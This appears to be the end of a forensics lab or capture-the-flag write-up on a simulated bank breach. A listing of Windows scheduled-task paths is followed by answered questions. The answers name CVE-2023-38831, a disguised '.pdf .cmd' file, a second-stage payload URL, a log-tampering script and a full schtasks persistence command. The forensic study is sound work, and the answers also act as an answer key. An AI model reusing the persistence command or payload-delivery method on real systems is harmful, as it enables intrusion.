E:\C\Windows\System32\Tasks\Microsoft\Windows\.NET Framework\.NET Framework NGEN v4.0.30319 Critical
E:\C\Windows\System32\Tasks\Microsoft\Windows\Active Directory Rights Management Services Client\AD RMS Rights Policy Template Management (Automated)
E:\C\Windows\System32\Tasks\Microsoft\Windows\Active Directory Rights Management Services Client\AD RMS Rights Policy Template Management (Manual)
E:\C\Windows\System32\Tasks\Microsoft\Windows\AppID\EDP Policy Manager
E:\C\Windows\System32\Tasks\Microsoft\Windows\AppID\PolicyConverter
E:\C\Windows\System32\Tasks\Microsoft\Windows\AppID\VerifiedPublisherCertStoreCheck
E:\C\Windows\System32\Tasks\Microsoft\Windows\Application Experience\Microsoft Compatibility Appraiser
E:\C\Windows\System32\Tasks\Microsoft\Windows\Application Experience\ProgramDataUpdater
E:\C\Windows\System32\Tasks\Microsoft\Windows\Application Experience\StartupAppTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\ApplicationData\appuriverifierdaily
E:\C\Windows\System32\Tasks\Microsoft\Windows\ApplicationData\appuriverifierinstall
E:\C\Windows\System32\Tasks\Microsoft\Windows\ApplicationData\CleanupTemporaryState
E:\C\Windows\System32\Tasks\Microsoft\Windows\ApplicationData\DsSvcCleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\AppxDeploymentClient\Pre-staged app cleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\Autochk\Proxy
E:\C\Windows\System32\Tasks\Microsoft\Windows\BitLocker\BitLocker Encrypt All Drives
E:\C\Windows\System32\Tasks\Microsoft\Windows\BitLocker\BitLocker MDM policy Refresh
E:\C\Windows\System32\Tasks\Microsoft\Windows\Bluetooth\UninstallDeviceTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\BrokerInfrastructure\BgTaskRegistrationMaintenanceTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient\AikCertEnrollTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient\CryptoPolicyTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient\KeyPreGenTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient\SystemTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient\UserTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\CertificateServicesClient\UserTask-Roam
E:\C\Windows\System32\Tasks\Microsoft\Windows\Chkdsk\ProactiveScan
E:\C\Windows\System32\Tasks\Microsoft\Windows\Chkdsk\SyspartRepair
E:\C\Windows\System32\Tasks\Microsoft\Windows\Clip\License Validation
E:\C\Windows\System32\Tasks\Microsoft\Windows\CloudExperienceHost\CreateObjectTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Customer Experience Improvement Program\Consolidator
E:\C\Windows\System32\Tasks\Microsoft\Windows\Customer Experience Improvement Program\UsbCeip
E:\C\Windows\System32\Tasks\Microsoft\Windows\Data Integrity Scan\Data Integrity Scan
E:\C\Windows\System32\Tasks\Microsoft\Windows\Data Integrity Scan\Data Integrity Scan for Crash Recovery
E:\C\Windows\System32\Tasks\Microsoft\Windows\Defrag\ScheduledDefrag
E:\C\Windows\System32\Tasks\Microsoft\Windows\Device Information\Device
E:\C\Windows\System32\Tasks\Microsoft\Windows\Device Setup\Metadata Refresh
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\HandleCommand
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\HandleWnsCommand
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\IntegrityCheck
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\LocateCommandUserSession
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterDeviceAccountChange
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterDeviceLocationRightsChange
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterDevicePeriodic24
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterDevicePolicyChange
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterDeviceProtectionStateChanged
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterDeviceSettingChange
E:\C\Windows\System32\Tasks\Microsoft\Windows\DeviceDirectoryClient\RegisterUserDevice
E:\C\Windows\System32\Tasks\Microsoft\Windows\Diagnosis\Scheduled
E:\C\Windows\System32\Tasks\Microsoft\Windows\DirectX\DXGIAdapterCache
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskCleanup\SilentCleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskDiagnostic\Microsoft-Windows-DiskDiagnosticDataCollector
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskDiagnostic\Microsoft-Windows-DiskDiagnosticResolver
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskFootprint\Diagnostics
E:\C\Windows\System32\Tasks\Microsoft\Windows\DiskFootprint\StorageSense
E:\C\Windows\System32\Tasks\Microsoft\Windows\DUSM\dusmtask
E:\C\Windows\System32\Tasks\Microsoft\Windows\EDP\EDP App Launch Task
E:\C\Windows\System32\Tasks\Microsoft\Windows\EDP\EDP Auth Task
E:\C\Windows\System32\Tasks\Microsoft\Windows\EDP\EDP Inaccessible Credentials Task
E:\C\Windows\System32\Tasks\Microsoft\Windows\EDP\StorageCardEncryption Task
E:\C\Windows\System32\Tasks\Microsoft\Windows\ExploitGuard\ExploitGuard MDM policy Refresh
E:\C\Windows\System32\Tasks\Microsoft\Windows\Feedback\Siuf
E:\C\Windows\System32\Tasks\Microsoft\Windows\Feedback\Siuf\DmClient
E:\C\Windows\System32\Tasks\Microsoft\Windows\Feedback\Siuf\DmClientOnScenarioDownload
E:\C\Windows\System32\Tasks\Microsoft\Windows\File Classification Infrastructure\Property Definition Sync
E:\C\Windows\System32\Tasks\Microsoft\Windows\FileHistory\File History (maintenance mode)
E:\C\Windows\System32\Tasks\Microsoft\Windows\Flighting\OneSettings
E:\C\Windows\System32\Tasks\Microsoft\Windows\Flighting\OneSettings\RefreshCache
E:\C\Windows\System32\Tasks\Microsoft\Windows\HelloFace\FODCleanupTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\InstallService\ScanForUpdates
E:\C\Windows\System32\Tasks\Microsoft\Windows\InstallService\ScanForUpdatesAsUser
E:\C\Windows\System32\Tasks\Microsoft\Windows\InstallService\SmartRetry
E:\C\Windows\System32\Tasks\Microsoft\Windows\InstallService\WakeUpAndContinueUpdates
E:\C\Windows\System32\Tasks\Microsoft\Windows\InstallService\WakeUpAndScanForUpdates
E:\C\Windows\System32\Tasks\Microsoft\Windows\LanguageComponentsInstaller\Installation
E:\C\Windows\System32\Tasks\Microsoft\Windows\LanguageComponentsInstaller\ReconcileLanguageResources
E:\C\Windows\System32\Tasks\Microsoft\Windows\LanguageComponentsInstaller\Uninstallation
E:\C\Windows\System32\Tasks\Microsoft\Windows\License Manager\TempSignedLicenseExchange
E:\C\Windows\System32\Tasks\Microsoft\Windows\Location\Notifications
E:\C\Windows\System32\Tasks\Microsoft\Windows\Location\WindowsActionDialog
E:\C\Windows\System32\Tasks\Microsoft\Windows\Maintenance\WinSAT
E:\C\Windows\System32\Tasks\Microsoft\Windows\Management\Provisioning
E:\C\Windows\System32\Tasks\Microsoft\Windows\Management\Provisioning\Cellular
E:\C\Windows\System32\Tasks\Microsoft\Windows\Management\Provisioning\Logon
E:\C\Windows\System32\Tasks\Microsoft\Windows\Maps\MapsToastTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Maps\MapsUpdateTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\MemoryDiagnostic\ProcessMemoryDiagnosticEvents
E:\C\Windows\System32\Tasks\Microsoft\Windows\MemoryDiagnostic\RunFullMemoryDiagnostic
E:\C\Windows\System32\Tasks\Microsoft\Windows\Mobile Broadband Accounts\MNO Metadata Parser
E:\C\Windows\System32\Tasks\Microsoft\Windows\MUI\LPRemove
E:\C\Windows\System32\Tasks\Microsoft\Windows\Multimedia\SystemSoundsService
E:\C\Windows\System32\Tasks\Microsoft\Windows\NetTrace\GatherNetworkInfo
E:\C\Windows\System32\Tasks\Microsoft\Windows\NlaSvc\WiFiTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Offline Files\Background Synchronization
E:\C\Windows\System32\Tasks\Microsoft\Windows\Offline Files\Logon Synchronization
E:\C\Windows\System32\Tasks\Microsoft\Windows\PI\Secure-Boot-Update
E:\C\Windows\System32\Tasks\Microsoft\Windows\PI\Sqm-Tasks
E:\C\Windows\System32\Tasks\Microsoft\Windows\Plug and Play\Device Install Group Policy
E:\C\Windows\System32\Tasks\Microsoft\Windows\Plug and Play\Device Install Reboot Required
E:\C\Windows\System32\Tasks\Microsoft\Windows\Plug and Play\Sysprep Generalize Drivers
E:\C\Windows\System32\Tasks\Microsoft\Windows\Power Efficiency Diagnostics\AnalyzeSystem
E:\C\Windows\System32\Tasks\Microsoft\Windows\Printing\EduPrintProv
E:\C\Windows\System32\Tasks\Microsoft\Windows\PushToInstall\LoginCheck
E:\C\Windows\System32\Tasks\Microsoft\Windows\PushToInstall\Registration
E:\C\Windows\System32\Tasks\Microsoft\Windows\Ras\MobilityManager
E:\C\Windows\System32\Tasks\Microsoft\Windows\RecoveryEnvironment\VerifyWinRE
E:\C\Windows\System32\Tasks\Microsoft\Windows\Registry\RegIdleBackup
E:\C\Windows\System32\Tasks\Microsoft\Windows\RemoteAssistance\RemoteAssistanceTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Servicing\StartComponentCleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\SettingSync\BackgroundUploadTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\SettingSync\NetworkStateChangeTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\SharedPC\Account Cleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\Shell\CreateObjectTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Shell\FamilySafetyMonitor
E:\C\Windows\System32\Tasks\Microsoft\Windows\Shell\FamilySafetyRefreshTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Shell\IndexerAutomaticMaintenance
E:\C\Windows\System32\Tasks\Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTaskLogon
E:\C\Windows\System32\Tasks\Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTaskNetwork
E:\C\Windows\System32\Tasks\Microsoft\Windows\SpacePort\SpaceAgentTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\SpacePort\SpaceManagerTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Speech\HeadsetButtonPress
E:\C\Windows\System32\Tasks\Microsoft\Windows\Speech\SpeechModelDownloadTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\Storage Tiers Management\Storage Tiers Management Initialization
E:\C\Windows\System32\Tasks\Microsoft\Windows\Storage Tiers Management\Storage Tiers Optimization
E:\C\Windows\System32\Tasks\Microsoft\Windows\Subscription\EnableLicenseAcquisition
E:\C\Windows\System32\Tasks\Microsoft\Windows\Subscription\LicenseAcquisition
E:\C\Windows\System32\Tasks\Microsoft\Windows\Sysmain\HybridDriveCachePrepopulate
E:\C\Windows\System32\Tasks\Microsoft\Windows\Sysmain\HybridDriveCacheRebalance
E:\C\Windows\System32\Tasks\Microsoft\Windows\Sysmain\ResPriStaticDbSync
E:\C\Windows\System32\Tasks\Microsoft\Windows\Sysmain\WsSwapAssessmentTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\SystemRestore\SR
E:\C\Windows\System32\Tasks\Microsoft\Windows\Task Manager\Interactive
E:\C\Windows\System32\Tasks\Microsoft\Windows\TextServicesFramework\MsCtfMonitor
E:\C\Windows\System32\Tasks\Microsoft\Windows\Time Synchronization\ForceSynchronizeTime
E:\C\Windows\System32\Tasks\Microsoft\Windows\Time Synchronization\SynchronizeTime
E:\C\Windows\System32\Tasks\Microsoft\Windows\Time Zone\SynchronizeTimeZone
E:\C\Windows\System32\Tasks\Microsoft\Windows\TPM\Tpm-HASCertRetr
E:\C\Windows\System32\Tasks\Microsoft\Windows\TPM\Tpm-Maintenance
E:\C\Windows\System32\Tasks\Microsoft\Windows\UNP\RunUpdateNotificationMgr
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\AC Power Download
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\Backup Scan
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\Maintenance Install
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\Schedule Scan
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\Schedule Scan Static Task
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\UpdateModelTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\USO_UxBroker
E:\C\Windows\System32\Tasks\Microsoft\Windows\UPnP\UPnPHostConfig
E:\C\Windows\System32\Tasks\Microsoft\Windows\USB\Usb-Notifications
E:\C\Windows\System32\Tasks\Microsoft\Windows\User Profile Service\HiveUploadTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\WaaSMedic\PerformRemediation
E:\C\Windows\System32\Tasks\Microsoft\Windows\WCM\WiFiTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\WDI\ResolutionHost
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Defender\Windows Defender Cache Maintenance
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Defender\Windows Defender Cleanup
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Defender\Windows Defender Verification
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Error Reporting\QueueReporting
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Filtering Platform\BfeOnServiceStartTypeChange
E:\C\Windows\System32\Tasks\Microsoft\Windows\Windows Media Sharing\UpdateLibrary
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsColorSystem\Calibration Loader
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsUpdate\RUXIM
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsUpdate\Scheduled Start
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsUpdate\RUXIM\RUXIMDisplay
E:\C\Windows\System32\Tasks\Microsoft\Windows\WindowsUpdate\RUXIM\RUXIMSync
E:\C\Windows\System32\Tasks\Microsoft\Windows\Wininet\CacheTask
E:\C\Windows\System32\Tasks\Microsoft\Windows\WlanSvc\CDSSync
E:\C\Windows\System32\Tasks\Microsoft\Windows\WOF\WIM-Hash-Management
E:\C\Windows\System32\Tasks\Microsoft\Windows\WOF\WIM-Hash-Validation
E:\C\Windows\System32\Tasks\Microsoft\Windows\Work Folders\Work Folders Logon Synchronization
E:\C\Windows\System32\Tasks\Microsoft\Windows\Work Folders\Work Folders Maintenance Work
E:\C\Windows\System32\Tasks\Microsoft\Windows\Workplace Join\Automatic-Device-Join
E:\C\Windows\System32\Tasks\Microsoft\Windows\Workplace Join\Recovery-Check
E:\C\Windows\System32\Tasks\Microsoft\Windows\WwanSvc\NotificationTask
E:\C\Windows\System32\Tasks\Microsoft\XblGameSave\XblGameSaveTask

E:\C\Windows\System32\Tasks>
```

1. In your investigation into the FinTrust Bank breach, you found an application that was the entry point for the attack. Which application was used to download the malicious file ? telegram
2. Finding out when the attack started is critical. What is the UTC timestamp for when the suspicious file was first downloaded ? 2024-02-03 07:33:20
3. Knowing which vulnerability was exploited is key to improving security. What is the CVE identifier of the vulnerability used in this attack ? CVE-2023-38831
4. In examining the downloaded archive, you noticed a file in with an odd extension indicating it might be malicious. What is the name of this file ? SANS SEC401.pdf .cmd
5. Uncovering the methods of payload delivery helps in understanding the attack vectors used. What is the URL used by the attacker to download the second stage of the malware ? http://172.18.35.10:8000/amanwhogetsnorest.jpg
6. To further understand how attackers cover their tracks, identify the script they used to tamper with the event logs. What is the script name ? Eventlogs.ps1
7. Knowing when unauthorized actions happened helps in understanding the attack. What is the UTC timestamp for when the script that tampered with event logs was run ? 2024-02-03 07:38:01
8. We need to identify if the attacker maintained access to the machine. What is the command used by the attacker for persistence ? schtasks /create /sc minute /mo 3 /tn "whoisthebaba" /tr C:\Windows\Temp\run.bat /RL HIGHEST
9. To understand the attacker's data exfiltration strategy, we need to locate where they stored their harvested data. What is the full path of the file storing the data collected by one of the attacker's tools in preparation for data exfiltration ? C:\Users\Administrator\AppData\Local\Temp\BL4356.txt